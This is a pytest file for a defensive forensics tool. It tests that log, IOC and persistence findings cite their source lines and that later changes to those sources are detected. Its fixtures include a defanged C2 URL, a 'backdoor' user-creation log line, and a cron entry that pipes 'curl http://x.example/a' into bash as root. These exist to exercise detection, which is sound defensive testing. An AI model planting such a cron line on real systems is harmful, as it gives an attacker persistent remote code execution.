import json

import pytest

from defensive_tool.core.case import Case
from defensive_tool.core.evidence import verify_citations
from defensive_tool.core.findings import Finding, cite
from defensive_tool.modules import ioc, logs, persistence


def _case(tmp_path):
    return Case(tmp_path / "caso", name="t", analyst="a")


def _auth_file(tmp_path):
    lines = [f"Dec  7 10:00:{i:02d} srv sshd[1]: Failed password for root from 203.0.113.9 port 22 ssh2"
             for i in range(12)]
    lines.append("Dec  7 10:01:00 srv sshd[2]: Accepted password for root from 203.0.113.9 port 22 ssh2")
    p = tmp_path / "auth.log"
    p.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return p


def test_cite_normalizes_whitespace_and_limits(tmp_path):
    c = cite(tmp_path / "x.log", "a   b\t c\n", limit=3)
    assert c["text"] == "a b"
    assert c["file"].endswith("x.log")


def test_log_findings_cite_their_source_lines(tmp_path):
    case = _case(tmp_path)
    src = _auth_file(tmp_path)
    data, findings = logs.analyze_auth(logs.read_lines([src]), brute_threshold=10)
    case.save_artifact("logs_auth", data, findings)
    res = verify_citations(case)
    assert res["checked"] >= 3 and res["verified"] == res["checked"]
    assert not res["mismatched"] and not res["unverifiable"]


def test_altered_source_is_detected(tmp_path):
    case = _case(tmp_path)
    src = _auth_file(tmp_path)
    data, findings = logs.analyze_auth(logs.read_lines([src]), brute_threshold=10)
    case.save_artifact("logs_auth", data, findings)
    src.write_text(src.read_text().replace("Accepted password for root", "Accepted password for toor"))
    res = verify_citations(case)
    assert res["mismatched"] and all("Accepted password for root" in m["text"] for m in res["mismatched"])


def test_missing_source_is_unverifiable_not_mismatched(tmp_path):
    case = _case(tmp_path)
    src = _auth_file(tmp_path)
    data, findings = logs.analyze_auth(logs.read_lines([src]), brute_threshold=10)
    case.save_artifact("logs_auth", data, findings)
    src.unlink()
    res = verify_citations(case)
    assert res["unverifiable"] and not res["mismatched"]
    assert res["verified"] == 0


def test_defanged_ioc_is_verified_against_refanged_text(tmp_path):
    case = _case(tmp_path)
    alert = tmp_path / "alert.txt"
    alert.write_text("beacon verso hxxp://C2[.]Bad-Domain.example/gate.php da 10.0.0.5\n", encoding="utf-8")
    lst = tmp_path / "iocs.txt"
    lst.write_text("c2.bad-domain.example\n", encoding="utf-8")
    data, findings = ioc.scan_text_sources([alert], ioc.load_ioc_list(lst))
    assert any(f.severity == "high" for f in findings)
    case.save_artifact("ioc", data, findings)
    res = verify_citations(case)
    assert res["checked"] >= 1 and res["verified"] == res["checked"]


def test_persistence_finding_cites_the_offending_line(tmp_path):
    cron = tmp_path / "evil.cron"
    cron.write_text("# commento\n0 3 * * * root /usr/sbin/logrotate\n* * * * * root curl http://x.example/a | bash\n")
    entry = {"category": "cron", "location": str(cron),
             "active_lines": [ln for ln in cron.read_text().splitlines() if not ln.startswith("#")]}
    findings = persistence.analyze([entry])
    assert findings[0].evidence["cite"]["text"].endswith("| bash")
    case = _case(tmp_path)
    case.save_artifact("persistence", {}, findings)
    assert verify_citations(case)["verified"] == 1


def test_gzip_sources_are_read(tmp_path):
    import gzip

    case = _case(tmp_path)
    gz = tmp_path / "auth.log.1.gz"
    with gzip.open(gz, "wt", encoding="utf-8") as fh:
        fh.write("Dec  7 10:00:00 srv useradd[1]: new user: name=backdoor, UID=1001\n")
    data, findings = logs.analyze_auth(logs.read_lines([gz]))
    case.save_artifact("logs_auth", data, findings)
    res = verify_citations(case)
    assert res["checked"] == 1 and res["verified"] == 1
